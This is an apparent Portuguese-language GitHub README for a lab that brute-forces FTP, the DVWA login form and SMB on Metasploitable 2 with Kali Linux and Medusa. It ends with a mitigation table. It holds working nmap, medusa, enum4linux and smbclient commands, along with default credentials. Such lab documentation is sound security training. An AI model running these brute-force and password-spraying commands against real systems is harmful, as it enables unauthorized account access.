# 🛡️ Auditoria de Autenticação e Força Bruta com Kali Linux e Medusa

![Badge Status](https://shields.io)
![Badge Ambiente](https://shields.io)

## 📋 Sobre o Projeto
Este repositório documenta a implementação prática de um laboratório controlado de segurança ofensiva e defensiva. O objetivo é simular ataques automatizados contra mecanismos de autenticação (Força Bruta, Dicionário e *Password Spraying*) utilizando o **Kali Linux** e a ferramenta **Medusa** contra serviços vulneráveis hospedados no **Metasploitable 2**, propondo em seguida medidas reais de mitigação.

> ⚠️ **Aviso Legal:** Todos os testes documentados neste projeto foram executados exclusivamente em um ambiente virtualizado, isolado e intencionalmente vulnerável, estritamente para fins educacionais.

---

## 🏗️ Arquitetura do Ambiente

* **Hipervisor:** Oracle VM VirtualBox
* **Máquina Atacante:** Kali Linux (`192.168.56.101`)
* **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`)
* **Configuração de Rede:** *Host-Only Adapter* (Rede Exclusiva de Hospedeiro), garantindo total isolamento da internet e da rede local física.

![Arquitetura de Rede](images/01-arquitetura-rede.png)

---

## 🔍 1. Fase de Reconhecimento (Enumeração)

Antes de iniciar os testes de credenciais, foi realizada uma varredura de portas e serviços ativos no alvo utilizando o **Nmap**:

```bash
nmap -sV -sC -p 21,80,139,445 <IP_DO_METASPLOITABLE>
```

### Serviços Identificados:
* **Porta 21 (TCP):** `vsftpd 2.3.4` (Servidor FTP)
* **Porta 80 (TCP):** `Apache httpd 2.2.8` (Hospedando o DVWA - *Damn Vulnerable Web Application*)
* **Portas 139 e 445 (TCP):** `Samba smbd 3.X` (Serviço de compartilhamento SMB)

![Varredura Nmap](images/02-nmap-scan.png)

---

## ⚔️ 2. Execução dos Cenários de Ataque

### Cenário A: Força Bruta em FTP
O protocolo FTP transmite credenciais em texto claro e, sem políticas de bloqueio, permite múltiplas tentativas consecutivas.

* **Comando executado:**
```bash
medusa -h <IP_DO_METASPLOITABLE> -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```
* **Resultado:** Credencial válida identificada (`msfadmin:msfadmin` ou `user:user`).
* **Validação de Acesso:** Conexão realizada com sucesso via terminal utilizando `ftp <192.168.56.102>`.

![Ataque FTP Medusa](images/03-medusa-ftp.png)

---

### Cenário B: Automação em Formulário Web (DVWA)
Para atacar o formulário de login do DVWA (configurado no nível de segurança *Low*), foram mapeados os parâmetros da requisição `POST` (`username`, `password`, `Login`) e a mensagem de erro retornada pelo servidor (`Login failed`).

* **Comando executado:**
```bash
medusa -h <IP_DO_METASPLOITABLE> -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form -m FORM:"dvwa/login.php:post:username=&password=&Login=Login" -m DENY-SIGNAL:"Login failed"
```
* **Resultado:** O Medusa identificou com sucesso as credenciais administrativas da aplicação (`admin:password`).

![Ataque DVWA Medusa](images/04-medusa-dvwa.png)

---

### Cenário C: Enumeração e Password Spraying em SMB
Para evitar o bloqueio de contas por tentativas excessivas em um único usuário, utilizou-se a técnica de *Password Spraying* (testar uma única senha comum contra vários usuários válidos).

1. **Enumeração de Usuários:** Extração de contas existentes no sistema via sessão nula com `enum4linux`:
```bash
enum4linux -U <IP_DO_METASPLOITABLE>
```

2. **Execução do Password Spraying:** Testando a senha padrão `msfadmin` contra a lista de usuários válidos enumerados:
```bash
medusa -h <IP_DO_METASPLOITABLE> -U wordlists/usuarios.txt -p "msfadmin" -M smbnt
```

3. **Validação de Acesso:** Listagem dos diretórios compartilhados utilizando `smbclient`:
```bash
smbclient -L //<IP_DO_METASPLOITABLE> -U msfadmin
```

![Password Spraying SMB](images/05-medusa-smb.png)

---

## 🛡️ 3. Recomendações de Mitigação (Blue Team)

Para proteger ambientes reais contra os vetores explorados neste laboratório, recomenda-se a implementação das seguintes camadas de defesa:

| Serviço / Vetor | Vulnerabilidade Explorada | Medida de Mitigação Recomendada |
| :--- | :--- | :--- |
| **Geral (Todos)** | Tentativas ilimitadas de login e senhas fracas | Implementar **Autenticação Multifator (MFA)**, políticas de senhas fortes (12+ caracteres) e bloqueio temporário de conta (*Account Lockout*). |
| **FTP (Porta 21)** | Tráfego em texto claro e ausência de bloqueio por IP | Substituir o FTP pelo **SFTP** (via SSH) e configurar o **Fail2Ban** para banir IPs após 3 tentativas falhas. |
| **Aplicação Web (DVWA)** | Automação direta de requisições HTTP POST | Implementar **CAPTCHA**, tokens **Anti-CSRF** dinâmicos por requisição e *Rate Limiting* (limitação de taxa) no servidor web/WAF. |
| **SMB (Portas 139/445)** | Enumeração anônima (*Null Sessions*) e senhas padrão | Desabilitar o **SMBv1**, restringir o acesso anônimo no arquivo `smb.conf` (`restrict anonymous = 2`) e exigir assinatura de pacotes SMB. |

---

## 📁 Estrutura do Repositório

* `wordlists/`: Listas de usuários e senhas criadas para os testes controlados.
* `scripts/`: Script em Bash para automação dos comandos de reconhecimento e ataque.
* `images/`: Evidências (capturas de tela) de cada etapa executada no terminal.

